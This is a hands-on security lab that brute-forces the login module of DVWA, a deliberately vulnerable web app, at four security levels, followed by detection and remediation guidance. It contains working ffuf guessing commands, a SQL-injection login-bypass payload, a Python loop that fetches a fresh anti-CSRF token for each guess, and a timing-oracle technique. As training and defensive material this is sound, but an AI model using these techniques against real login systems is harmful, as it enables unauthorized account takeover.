# Lab: DVWA Brute Force

Recover a valid password from DVWA's login module at every security level, and watch a rate-limit control go from absent, to a delay you can invert into an oracle, to a token you can chain, to a lockout that finally works.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. Bind the
> container to 127.0.0.1 — these applications are deliberately vulnerable, and several ship with
> known-weak credentials.

**Module:** Authentication-Testing · **Target:** DVWA v1.10 (`vulnerables/web-dvwa`) · **Difficulty:** Beginner · **Time:** ~50 min · **OWASP:** A07:2021

> [!info] Provenance — this lab was executed
> Every response, byte count, timing measurement, `ffuf` result, script output, log line and
> database row below was captured on the authoring host against `vulnerables/web-dvwa` bound to
> `127.0.0.1:8081`. Timings depend on your hardware and the container's load; the *shape* of the
> timing — a two-second gap where there should be none — is the reproducible part, not the exact
> decimals.

## Objective

Find `admin`'s password with a wordlist, and keep finding it as the defence changes underneath you.
You will finish holding four things: the password itself, recovered in a run of eight requests; a
demonstration that the level which adds a two-second delay to failures made a *timing oracle* out
of a control meant to slow you down; a script that defeats a per-request anti-CSRF token by fetching
a fresh one each iteration; and the first level where your attack genuinely stops, along with the
database row that proves why. The proof is the string `Welcome to the password protected area admin`
in a response body.

## Prerequisites

Knowledge:

- The difference between a credential-stuffing attack, a password spray and an exhaustive brute
  force, and why the third is almost never the right choice — see
  [[Brute-Force-Protection-Rate-Limiting]] and [[Rate-limiting]].
- How to tell a successful login from a failed one without a human looking at the page: status
  code, response length, response content, redirect target, timing. [[Testing-for-Weak-Lock-Out-Mechanism]]
  covers the control being tested here.
- Anti-CSRF tokens: what they are for, and why they are a nuisance rather than a defence against
  this attack. See [[Cross-site-Request-Forgery-(CSRF-XSRF)]] and [[CSRF-Token-Flaws]].

Tooling:

- Docker, `curl`, `ffuf`, `python3`.
- **Not required:** Burp Suite. **Intruder** is the standard tool for this test and Burp's
  session-handling rules solve the token problem in step 6 without writing any code — both are
  documented in [[Intruder]] and [[Burp-Session-Handling-and-Macros]]. Neither is installed on the
  authoring host, so this lab uses `ffuf` for the simple cases and thirty lines of Python for the
  token-chained one. Writing that loop once is worth more than clicking through Intruder ten times,
  because it forces you to name the success condition explicitly.
- **Not required:** Hydra, Medusa or a password list from the internet. The wordlist here is eight
  entries typed by hand, because the point is the method, not the volume.

## Environment Setup

```bash
ss -tlnp | grep -E ':(8080|8081)\b' || echo 'both free'
docker run -d --name dvwa -p 127.0.0.1:8081:80 vulnerables/web-dvwa
sleep 12
curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8081/
```

```text
302
```

Browse to `http://127.0.0.1:8081/setup.php`, click **Create / Reset Database**, log in at
`/login.php` as `admin` / `password`, and set the level on `/security.php`. From the command line:

```bash
mkdir -p /tmp/awast-labs && cd /tmp/awast-labs && rm -f dvwa.jar

curl -s -c dvwa.jar http://127.0.0.1:8081/setup.php -o setup.html
T=$(grep -oP "name='user_token' value='\K[0-9a-f]{32}" setup.html)
curl -s -b dvwa.jar -c dvwa.jar -o /dev/null \
  -d "create_db=Create / Reset Database&user_token=$T" http://127.0.0.1:8081/setup.php

LT=$(curl -s -b dvwa.jar -c dvwa.jar http://127.0.0.1:8081/login.php \
     | grep -oP "name='user_token' value='\K[0-9a-f]{32}")
curl -s -b dvwa.jar -c dvwa.jar -o /dev/null \
  -d "username=admin&password=password&Login=Login&user_token=$LT" \
  http://127.0.0.1:8081/login.php

setlevel() {
  ST=$(curl -s -b dvwa.jar -c dvwa.jar http://127.0.0.1:8081/security.php \
       | grep -oP "name='user_token' value='\K[0-9a-f]{32}")
  curl -s -b dvwa.jar -c dvwa.jar -o /dev/null \
    -d "security=$1&seclev_submit=Submit&user_token=$ST" http://127.0.0.1:8081/security.php
  curl -s -b dvwa.jar http://127.0.0.1:8081/security.php \
    | grep -oP 'Security level is currently: <em>\K\w+'
}

setlevel low
```

```text
low
```

Write the wordlist. Eight entries, five of which are the real DVWA passwords for other accounts, so
you can see a hit stand out from misses:

```bash
printf '%s\n' letmein admin 123456 password qwerty abc123 charley letmein1 > pw.txt
```

The module under test is the *inner* login form at `/vulnerabilities/brute/`, not DVWA's own
`/login.php`. Keep the two separate in your head: `dvwa.jar` holds the session that lets you reach
the module; the credentials you are attacking are the module's.

## Walkthrough

### 1. Establish the two baselines

Before automating anything, send one request you know will fail and one you know will succeed, and
record how they differ. Everything downstream is a filter built on this difference.

```http
GET /vulnerabilities/brute/?username=admin&password=wrong&Login=Login HTTP/1.1
Host: 127.0.0.1:8081
Cookie: PHPSESSID=<your session>; security=low
```

```bash
curl -s -o /dev/null -b dvwa.jar -w 'fail_bytes=%{size_download}\n' \
  'http://127.0.0.1:8081/vulnerabilities/brute/?username=admin&password=wrong&Login=Login'
curl -s -o /dev/null -b dvwa.jar -w 'ok_bytes=%{size_download}\n' \
  'http://127.0.0.1:8081/vulnerabilities/brute/?username=admin&password=password&Login=Login'
```

```text
fail_bytes=4375
ok_bytes=4413
```

The distinguishing strings:

```text
Username and/or password incorrect.
Welcome to the password protected area admin
```

Both responses are HTTP 200 with no redirect. That is worth noticing on its own: any detection or
filtering built on status code alone sees nothing here.

Note the request shape while you are looking at it. Credentials are in a **GET query string**, which
means they are written into the web server access log, the browser history, any intermediate proxy
log, and the `Referer` header of every subsequent request from that page. That is a finding in its
own right, independent of the brute force — see
[[Testing-for-Credentials-Transported-over-an-Encrypted-Channel]].

### 2. Check for user enumeration before you attack the password

Attacking a password for a username that does not exist is wasted effort, so the enumeration test
comes first. Compare a wrong password for a *real* user with a wrong password for a fictional one:

```bash
curl -s -b dvwa.jar 'http://127.0.0.1:8081/vulnerabilities/brute/?username=admin&password=wrong&Login=Login' \
  -o a.html -w 'admin=%{size_download}\n'
curl -s -b dvwa.jar 'http://127.0.0.1:8081/vulnerabilities/brute/?username=nosuchuser&password=wrong&Login=Login' \
  -o b.html -w 'nosuchuser=%{size_download}\n'
cmp a.html b.html && echo IDENTICAL
```

```text
admin=4375
nosuchuser=4375
IDENTICAL
```

Byte-for-byte identical, so **no username enumeration through response content at this level**. Two
lessons here, and the second is the more useful one.

First, the negative result is a real result — record it, because it tells you the account list has
to come from somewhere else.

Second, this test initially appeared to *succeed*: the first attempt at it returned 4458 bytes for
`admin` against 4375 for `nosuchuser`. Diffing the two bodies showed the entire 83-byte difference
was a one-shot flash message, `<div class="message">Security level set to low</div>`, left over from
the `setlevel` call immediately before. **Any state-changing request you make between measurements
can invent a difference that is not there.** Always diff the bodies before you believe a length
delta, and re-measure from a settled state. This single habit prevents a large fraction of
false-positive enumeration findings.

The other enumeration channels are worth testing separately — response timing, account-lock
messages, and the password-reset and registration flows, which frequently disagree with the login
form about whether an account exists. See [[Username-Enumeration-via-Different-Responses]],
[[Username-Enumeration-via-Response-Timing]] and [[Username-Enumeration-via-Account-Lock]].

### 3. Read the Low sink

```php
if( isset( $_GET[ 'Login' ] ) ) {
	// Get username
	$user = $_GET[ 'username' ];

	// Get password
	$pass = $_GET[ 'password' ];
	$pass = md5( $pass );

	// Check the database
	$query  = "SELECT * FROM `users` WHERE user = '$user' AND password = '$pass';";
	$result = mysqli_query($GLOBALS["___mysqli_ston"],  $query ) or die( … );

	if( $result && mysqli_num_rows( $result ) == 1 ) {
		…
		$html .= "<p>Welcome to the password protected area {$user}</p>";
	}
	else {
		$html .= "<pre><br />Username and/or password incorrect.</pre>";
	}
}
```

There is no attempt counter, no delay, no lockout, no token and no CAPTCHA. There are also two
independent flaws visible in four lines: `$user` is concatenated into SQL unescaped, and passwords
are stored as **unsalted MD5**, which is a password-storage finding to raise whether or not you ever
crack one — see [[Offline-Password-Cracking]].

### 4. Brute force it

`ffuf` needs a way to recognise success. The two obvious filters are "response size is not the
failure size" and "the body matches a regex":

```bash
SID=$(grep PHPSESSID dvwa.jar | awk '{print $7}')

ffuf -u 'http://127.0.0.1:8081/vulnerabilities/brute/?username=admin&password=FUZZ&Login=Login' \
     -w pw.txt -H "Cookie: PHPSESSID=$SID; security=low" -fs 4375 -s
```

```text
password
```

One line of output, because `-fs 4375` filtered out every response whose length equalled the
baseline failure. Run it once without a filter to see what the tool is actually deciding between:

```bash
ffuf -u 'http://127.0.0.1:8081/vulnerabilities/brute/?username=admin&password=FUZZ&Login=Login' \
     -w pw.txt -H "Cookie: PHPSESSID=$SID; security=low" -mc all
```

```text
letmein1   [Status: 200, Size: 4375, Words: 175, Lines: 109, Duration: 1ms]
abc123     [Status: 200, Size: 4375, Words: 175, Lines: 109, Duration: 1ms]
letmein    [Status: 200, Size: 4375, Words: 175, Lines: 109, Duration: 1ms]
qwerty     [Status: 200, Size: 4375, Words: 175, Lines: 109, Duration: 2ms]
123456     [Status: 200, Size: 4375, Words: 175, Lines: 109, Duration: 3ms]
password   [Status: 200, Size: 4413, Words: 179, Lines: 109, Duration: 3ms]
charley    [Status: 200, Size: 4375, Words: 175, Lines: 109, Duration: 4ms]
admin      [Status: 200, Size: 4375, Words: 175, Lines: 109, Duration: 4ms]
```

Every attempt returns HTTP 200. The signal is a 38-byte difference. Eight requests in well under a
second, and no control anywhere in the path noticed.

Prefer a **content matcher** to a size filter when you can, because a page with a rotating banner,
a CSRF token of varying length, or a timestamp will break a size filter and not a regex:

```bash
ffuf -u 'http://127.0.0.1:8081/vulnerabilities/brute/?username=admin&password=FUZZ&Login=Login' \
     -w pw.txt -H "Cookie: PHPSESSID=$SID; security=low" \
     -mr 'Welcome to the password protected area' -s
```

```text
password
```

### 5. Skip the brute force entirely — SQL injection in the username

The Low handler concatenates `$user` into the query. Terminate the string and comment away the
password comparison, and the query matches on username alone:

```sql
SELECT * FROM `users` WHERE user = 'admin' -- -' AND password = '<md5>';
```

```http
GET /vulnerabilities/brute/?username=admin%27%20--%20-&password=anything&Login=Login HTTP/1.1
Host: 127.0.0.1:8081
Cookie: PHPSESSID=<your session>; security=low
```

```bash
curl -s -b dvwa.jar --get \
  --data-urlencode "username=admin' -- -" \
  --data-urlencode "password=anything" \
  --data-urlencode "Login=Login" \
  'http://127.0.0.1:8081/vulnerabilities/brute/' \
  | grep -aoE "Welcome to the password protected area.*"
```

```text
Welcome to the password protected area admin' -- -</p><img src="/hackable/users/admin.jpg" />
```

Authenticated in one request, without knowing or guessing the password. The echoed username still
contains the payload, which is the tell that you are looking at injection rather than a lucky guess.

This is the most important habit in the lab: **before you brute force a login, test it for
injection.** A rate limit constrains guessing and does nothing at all about a query the application
builds wrong. See [[Authentication-Bypass-SQL-Injection]] and [[Lab-DVWA-SQL-Injection]].

### 6. Medium — a delay that leaks the answer

```bash
setlevel medium
for p in wrong password; do
  curl -s -o /dev/null -b dvwa.jar -w "pw=$p time=%{time_total}\n" \
    "http://127.0.0.1:8081/vulnerabilities/brute/?username=admin&password=$p&Login=Login"
done
```

```text
pw=wrong time=2.002122
pw=password time=0.001445
```

Medium adds `mysqli_real_escape_string()` on both fields — which closes step 5 — and one more line:

```php
	else {
		// Login failed
		sleep( 2 );
		$html .= "<pre><br />Username and/or password incorrect.</pre>";
	}
```

The delay is applied **on failure only**. That inverts its purpose. It slows you down, yes — but it
also means the *fastest* response in the run is the correct password, so timing alone identifies the
hit even if the page bodies were made identical. A control intended to raise the cost of guessing
has become a side channel that removes the need to read the response at all.

Confirm the injection is gone, then measure the real cost:

```bash
curl -s -b dvwa.jar --get --data-urlencode "username=admin' -- -" \
  --data-urlencode "password=x" --data-urlencode "Login=Login" \
  'http://127.0.0.1:8081/vulnerabilities/brute/' \
  | grep -aoE "Welcome to the password protected area.*|Username and/or password incorrect\."
```

```text
Username and/or password incorrect.
```

```bash
SID=$(grep PHPSESSID dvwa.jar | awk '{print $7}')
time ffuf -u 'http://127.0.0.1:8081/vulnerabilities/brute/?username=admin&password=FUZZ&Login=Login' \
     -w pw.txt -H "Cookie: PHPSESSID=$SID; security=medium" \
     -mr 'Welcome to the password protected area' -s -t 8
```

```text
password
ffuf …  0.00s user 0.02s system 0% cpu 20.015 total
```

Twenty seconds for eight candidates — and that is the number that shows why a fixed per-request
delay is a weak control. It is **per request**, so it is defeated by concurrency: the delay does
not accumulate across parallel connections, it only sets a floor on each one. Raising `-t` from 8 to
64 divides the wall-clock cost by eight and the server does not care. A delay that scales with the
number of *failures for that account* — or better, one that stops accepting attempts at all — is the
control that actually works.

Two more notes for the report. The delay is a fixed `sleep(2)`, not jittered, so it is trivially
distinguishable from network variance; and applying it to failures only is the specific mistake,
because a constant delay applied to *every* outcome would have leaked nothing.

### 7. High — a per-request anti-CSRF token

```bash
setlevel high
curl -s -b dvwa.jar -o /dev/null -w 'status=%{http_code} redirect=%{redirect_url}\n' \
  'http://127.0.0.1:8081/vulnerabilities/brute/?username=admin&password=password&Login=Login&user_token=00000000000000000000000000000000'
```

```text
status=302 redirect=http://127.0.0.1:8081/vulnerabilities/brute/index.php
```

A stale token is rejected with a redirect, so `ffuf` — which replays one fixed request — is finished
here. High adds `checkToken()`, `stripslashes()` before escaping, and a randomised delay:

```php
	// Check Anti-CSRF token
	checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ], 'index.php' );
	…
	else {
		// Login failed
		sleep( rand( 0, 3 ) );
		…
	}
…
// Generate Anti-CSRF token
generateSessionToken();
```

The token is regenerated on every page render, so the attack is not blocked — it is made
**stateful**. Fetch the page, extract the token, spend it on one guess, repeat:

```python
import http.cookiejar
import re
import sys
import time
import urllib.parse
import urllib.request

BASE = "http://127.0.0.1:8081/vulnerabilities/brute/"
SID = sys.argv[1]
TOKEN_RE = re.compile(r"name='user_token' value='([0-9a-f]{32})'")

jar = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
op.addheaders = [("Cookie", f"PHPSESSID={SID}; security=high")]


def attempt(user, pw):
    # 1. GET the form to mint a fresh token for this session.
    token = TOKEN_RE.search(op.open(BASE).read().decode("utf8", "replace")).group(1)
    # 2. Spend it on exactly one guess.
    q = urllib.parse.urlencode(
        {"username": user, "password": pw, "Login": "Login", "user_token": token}
    )
    body = op.open(f"{BASE}?{q}").read().decode("utf8", "replace")
    return "Welcome to the password protected area" in body


for pw in [line.strip() for line in open("pw.txt")]:
    t0 = time.time()
    ok = attempt("admin", pw)
    print(f"{pw:10s} {'HIT' if ok else 'miss':4s}  {time.time() - t0:.2f}s", flush=True)
    if ok:
        break
```

```bash
SID=$(grep PHPSESSID dvwa.jar | awk '{print $7}')
time python3 brute_high.py "$SID"
```

```text
letmein    miss  1.00s
admin      miss  2.00s
123456     miss  0.00s
password   HIT   0.00s
python3 brute_high.py "$SID"  0.06s user 0.00s system 1% cpu 3.070 total
```

Four requests, three seconds, token and all. Read the timings: `rand(0, 3)` produced 1, 2 and 0
seconds for the three misses, and the hit — as at Medium — took no time at all. Randomising the
delay hides the *individual* measurement in noise but not the *aggregate*: a candidate that returns
in under 100 ms every time it is retried is the password, and the mean of a few retries separates
the classes cleanly.

The general rule is worth stating plainly, because it is a common misunderstanding: **an anti-CSRF
token is not a rate limit.** It stops a third-party site from submitting the form on a victim's
behalf. It does nothing to a client that is willing to render the page first, which every automated
tool can be told to do — that is exactly what Burp's session-handling macros exist for
([[Burp-Session-Handling-and-Macros]]). Cost: about ten lines of code and one extra request per
guess.

### 8. Impossible — a lockout that actually holds

```php
	// Default values
	$total_failed_login = 3;
	$lockout_time       = 15;
	$account_locked     = false;

	// Check the database (Check user information)
	$data = $db->prepare( 'SELECT failed_login, last_login FROM users WHERE user = (:user) LIMIT 1;' );
	$data->bindParam( ':user', $user, PDO::PARAM_STR );
	…
	if( ( $data->rowCount() == 1 ) && ( $row[ 'failed_login' ] >= $total_failed_login ) )  {
		$last_login = strtotime( $row[ 'last_login' ] );
		$timeout    = $last_login + ($lockout_time * 60);
		if( time() < $timeout ) {
			$account_locked = true;
		}
	}
```

Attack a low-value account — `pablo`, whose real password is `letmein` — so that locking it does not
interfere with the rest of the lab:

```bash
for i in 1 2 3; do
  UT=$(curl -s -b dvwa.jar -c dvwa.jar http://127.0.0.1:8081/vulnerabilities/brute/ \
       | grep -oP "name='user_token' value='\K[0-9a-f]{32}")
  curl -s -b dvwa.jar -c dvwa.jar \
    -d "username=pablo&password=bad$i&Login=Login&user_token=$UT" \
    http://127.0.0.1:8081/vulnerabilities/brute/ -o /dev/null
done

UT=$(curl -s -b dvwa.jar -c dvwa.jar http://127.0.0.1:8081/vulnerabilities/brute/ \
     | grep -oP "name='user_token' value='\K[0-9a-f]{32}")
curl -s -b dvwa.jar -c dvwa.jar \
  -d "username=pablo&password=letmein&Login=Login&user_token=$UT" \
  http://127.0.0.1:8081/vulnerabilities/brute/ | grep -aoE 'Username and/or password[^<]*'
```

```text
Username and/or password incorrect.
```

The **correct** password is now refused. The rendered message, with tags stripped:

```text
Username and/or password incorrect.
Alternative, the account has been locked because of too many failed logins.
If this is the case, please try again in 15 minutes.
```

And the state behind it:

```bash
docker exec dvwa mysql -uroot -pp@ssw0rd dvwa \
  -e "select user, failed_login, last_login from users where user='pablo';"
```

```text
user	failed_login	last_login
pablo	4	2026-08-20 15:49:40
```

Four failures recorded, threshold three, lockout window fifteen minutes measured from `last_login`.
Wait out the window and the correct password is accepted again, with the counter reset to zero and a
warning shown to the legitimate user:

```text
Welcome to the password protected area pablo
```

Name the properties that make this level different, because these are what you recommend:

- The counter is **server-side, per account, in the database.** It is not a cookie, a hidden field
  or an in-memory counter that a restart clears, and it cannot be reset by the attacker.
- The switch to a **prepared statement** removes the injection route from step 5 permanently.
  Escaping (Medium) prevented that one payload; parameterisation makes the class impossible.
- The form is **POST only** and the token is checked, so the credentials leave the URL, the access
  log and the `Referer`.
- The failure message is **identical whether the account is locked, does not exist, or simply had
  the wrong password** — the code comment says outright that revealing the lock "would allow for
  user enumeration". That single design choice is why step 2 found nothing.
- The delay on failure is `rand(2, 4)` and applied on the failure path, which is still an oracle;
  the lockout is what makes it irrelevant, since you run out of attempts before the timing sample is
  useful.

The honest weakness to record: a per-account lockout is a **denial-of-service primitive**. Three
requests lock any account whose username you know, indefinitely if you repeat them. That is why
modern guidance prefers throttling with exponential backoff, IP and device reputation, and a second
factor over hard lockouts — and why the enumeration test in step 2 matters so much, because an
attacker who cannot list usernames cannot lock everyone out. See
[[Broken-Brute-Force-Protection-IP-Block]] and
[[Broken-brute-force-protection-(multiple-credentials-per-request)]] for the ways real
implementations of this control fail.

## Expected Result

> [!success] Proof of exploitation
> At **Low**, `ffuf` returns exactly one candidate from an eight-word list — `password` — and the
> response for it is 4413 bytes against the 4375-byte failure baseline and contains
> `Welcome to the password protected area admin`. At **High**, where a fresh 32-hex anti-CSRF token
> is required per request, the Python token-chaining loop prints `password   HIT` after three misses,
> in 3.07 seconds total. At **Impossible**, three wrong guesses against `pablo` cause the *correct*
> password `letmein` to be refused, and `select failed_login from users where user='pablo'` returns
> `4`.

## Detection

| Source | Signal |
| --- | --- |
| Web server access log | Unusually strong at Low and Medium, because the credentials are in the query string: `172.17.0.1 - - [20/Aug/2026:15:26:52 +0000] "GET /vulnerabilities/brute/?username=admin&password=wrong&Login=Login HTTP/1.1" 200 4730 "-" "curl/8.20.0"`. A burst of these from one source with a varying `password=` parameter is unmistakable. This is a *logging* vulnerability as much as a detection opportunity — those passwords are now in a plaintext file, in backups, and in whatever ships the logs. |
| Web server access log at High and Impossible | Much weaker, and instructive: the request pairs become `"GET /vulnerabilities/brute/ HTTP/1.1" 200 4702` followed by `"POST /vulnerabilities/brute/ HTTP/1.1" 200 4907`, repeating. The credentials are gone from the log, but the **GET-then-POST pair repeating every second or two from one client** is a better signal than any payload match, because it is the token-fetch loop and no human browses that way. |
| Application authentication log | The correct place, and DVWA has none — a finding in itself. Log every attempt with username, source IP, user agent, outcome and timestamp, then alert on failures-per-account, failures-per-IP, and one IP touching many accounts (a spray, which per-account thresholds miss entirely). |
| Database | At Impossible the state is queryable: `failed_login` and `last_login` per user. A non-zero `failed_login` across many accounts at once is a spray in progress. |
| Rate of `User-Agent: curl/…` | Present in this capture and genuinely useful against unsophisticated attempts — and trivially forged, so treat it as enrichment, never as a control. |
| Timing side channel | Not a defender signal but a defender *liability*: the two-second gap in step 6 is visible to anyone who can send two requests, and no amount of logging changes that. Fix the code. |

What a defender would **not** see: at Low the whole attack is eight HTTP 200 responses to a
legitimate endpoint with legitimate parameters — nothing malformed, no error, no unusual status
code. Detection built on status codes or WAF signatures sees a normal login page being used. The
signal is *rate and distribution*, and you only get it if the application logs authentication
outcomes, which is the one thing this target does not do.

## Remediation

```php
<?php
// Corrected implementation — parameterised query, modern password hashing,
// exponential per-account backoff, and a response that says nothing.

$stmt = $db->prepare('SELECT id, password_hash, failed_login, locked_until
                        FROM users WHERE user = :user LIMIT 1');
$stmt->execute([':user' => $user]);
$row = $stmt->fetch();
$now = time();

// Refuse early if this account is in backoff — before touching the password.
if ($row && $row['locked_until'] !== null && $now < strtotime($row['locked_until'])) {
    usleep(random_int(200_000, 400_000));   // same delay distribution on every path
    fail_generic();                          // identical response for every failure
}

if ($row && password_verify($pass, $row['password_hash'])) {
    $db->prepare('UPDATE users SET failed_login = 0, locked_until = NULL WHERE id = :id')
       ->execute([':id' => $row['id']]);
    session_regenerate_id(true);             // no session fixation on login
    grant_session($row['id']);
    return;
}

// On failure, raise the cost for this account — exponential, not fixed.
if ($row) {
    $n       = $row['failed_login'] + 1;
    $backoff = min(2 * (2 ** min($n, 10)), 3600);
    $until   = ($n >= 5) ? date('Y-m-d H:i:s', $now + $backoff) : null;
    $db->prepare('UPDATE users SET failed_login = :n, locked_until = :u WHERE id = :id')
       ->execute([':n' => $n, ':u' => $until, ':id' => $row['id']]);
}

usleep(random_int(200_000, 400_000));
fail_generic();
```

Defence in depth, in priority order:

1. **Make the credential worth less than the attack costs.** Multi-factor authentication is the
   control that survives a leaked password, and no amount of rate limiting substitutes for it.
2. **Throttle with exponential backoff keyed on the account, and separately on the source IP and
   device**, rather than a hard lockout. Backoff imposes the cost on the attacker without handing
   them a denial-of-service switch. Keep the counter server-side and durable.
3. **Screen passwords against a breached-password corpus at registration and at change time.** Every
   password in this lab's wordlist is in the top thousand of every public list; blocking them is
   more effective than any throttle. See [[Testing-for-Weak-Password-Policy]].
4. **Store passwords with a memory-hard hash** — Argon2id or bcrypt via `password_hash()`. Unsalted
   MD5, as used here, means one database read is one full credential dump; see
   [[Offline-Password-Cracking]].
5. **Return one identical response for every failure** — same body, same status, same headers — and
   apply the same delay distribution to success and failure alike. Never distinguish "no such user"
   from "wrong password" from "locked".
6. **Use POST, over TLS, with an anti-CSRF token**, so credentials never enter a URL, a log, a
   history file or a `Referer`.
7. **Parameterise the query.** A login form is the highest-value injection target in the
   application; escaping is not equivalent to binding.
8. **Log every authentication outcome and alert on distribution**, not just on volume — one IP
   trying one password against ten thousand accounts is invisible to a per-account threshold.

The tempting-but-wrong fixes, all three of which appear as DVWA levels: a **fixed delay on failure**
(Medium) is a timing oracle and dissolves under concurrency; an **anti-CSRF token** (High) adds one
request per guess and stops nothing; and a **hard lockout** (Impossible) is real protection that
also hands an attacker an account-disabling primitive. Only the first two are outright mistakes —
but all three are commonly deployed *instead of* MFA and password screening rather than alongside
them.

## Cleanup

```bash
docker rm -f dvwa
rm -f /tmp/awast-labs/dvwa.jar /tmp/awast-labs/setup.html /tmp/awast-labs/pw.txt \
      /tmp/awast-labs/a.html /tmp/awast-labs/b.html /tmp/awast-labs/brute_high.py
```

If you plan to keep the container, note that `pablo` stays locked for fifteen minutes and DVWA's
access log now contains plaintext passwords in its query strings — another reason to destroy the
container rather than reuse it.

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `ffuf` reports every candidate as a hit | `-fs` was given the wrong baseline, or a flash message changed the page size | Re-measure the failure size from a settled state, or switch to `-mr 'Welcome to the password protected area'` |
| `ffuf` reports no hits at all | The `security` cookie in `-H` does not match the level you set | Set both cookies in the header and confirm with `setlevel` output |
| Everything returns the login page | The `PHPSESSID` expired | Re-run the authentication block and re-read `SID` from the jar |
| Requests return 302 to `index.php` | Level is High or Impossible and the anti-CSRF token is missing or stale | Fetch a fresh token per request — use the Python loop in step 7 |
| The SQL injection in step 5 returns "incorrect" | Level is Medium or above, where inputs are escaped | Expected; set the level back to `low` to reproduce |
| Medium run takes minutes | `sleep(2)` per failure at low concurrency | Raise `-t`; the delay is per request, not per client |
| Impossible level never locks the account | Fewer than three failures recorded, or the window already expired | Check `select failed_login, last_login from users` and count from there |
| Correct password rejected after testing | The account is locked | Wait fifteen minutes, or reset with `update users set failed_login=0 where user='pablo';` |

## References

- [DVWA — digininja/DVWA](https://github.com/digininja/DVWA) — upstream project; the per-level source quoted above is printed by the application's own **View Source** button.
- [ffuf — documentation](https://github.com/ffuf/ffuf) — the matcher and filter flags (`-mr`, `-mc`, `-fs`, `-t`) used in steps 4 and 6.
- [PHP Manual — `password_hash`](https://www.php.net/manual/en/function.password-hash.php) and [`password_verify`](https://www.php.net/manual/en/function.password-verify.php) — the storage functions the Remediation section uses.
- [OWASP Cheat Sheet Series — Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html) — generic error messages, throttling over lockout, and MFA.
- [OWASP Cheat Sheet Series — Password Storage Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html) — why unsalted MD5 is a reportable finding on its own.
- [OWASP Web Security Testing Guide — Testing for Weak Lock Out Mechanism](https://owasp.org/www-project-web-security-testing-guide/) — the methodology behind steps 6 to 8.
- [CWE-307: Improper Restriction of Excessive Authentication Attempts](https://cwe.mitre.org/data/definitions/307.html) and [CWE-521: Weak Password Requirements](https://cwe.mitre.org/data/definitions/521.html) — the weakness classes demonstrated.

## Related

- [[Brute-Force-Protection-Rate-Limiting]] — the control this lab tests, and the shapes it takes in real applications.
- [[Testing-for-Weak-Lock-Out-Mechanism]] — the OWASP test the Impossible level finally passes.
- [[Testing-for-Weak-Password-Policy]] — why the eight-word list worked at all.
- [[Username-Enumeration-via-Different-Responses]] — the enumeration channel step 2 tested for and did not find.
- [[Username-Enumeration-via-Response-Timing]] — the channel the Medium delay opens.
- [[Broken-Brute-Force-Protection-IP-Block]] — how IP-based throttles are bypassed in practice.
- [[Broken-brute-force-protection-(multiple-credentials-per-request)]] — the counter that counts requests instead of attempts.
- [[Authentication-Bypass-SQL-Injection]] — the shortcut in step 5, in depth.
- [[Offline-Password-Cracking]] — what unsalted MD5 storage means once the database is out.
- [[Intruder]] and [[Burp-Session-Handling-and-Macros]] — the professional tooling for steps 4 and 7.
- [[Testing-for-Credentials-Transported-over-an-Encrypted-Channel]] — the GET-query-string finding from step 1.
- DVWA-Lab-Setup — build instructions for the target used here.
